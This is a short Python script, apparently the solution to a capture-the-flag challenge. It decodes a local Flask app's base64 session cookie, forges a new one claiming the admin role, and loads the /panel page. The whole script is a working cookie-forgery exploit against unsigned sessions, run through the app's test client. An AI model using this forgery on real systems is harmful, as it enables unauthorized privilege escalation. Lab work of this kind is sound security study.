import base64, json, os, sys
sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "challenge"))
from app import app
c = app.test_client()
print("cookie выдали:", base64.b64decode(c.get("/").headers["Set-Cookie"].split("=",1)[1].split(";")[0]))
forged = base64.b64encode(json.dumps({"user": "guest", "role": "admin"}).encode()).decode()
c.set_cookie("session", forged)
print(c.get("/panel").get_data(as_text=True))
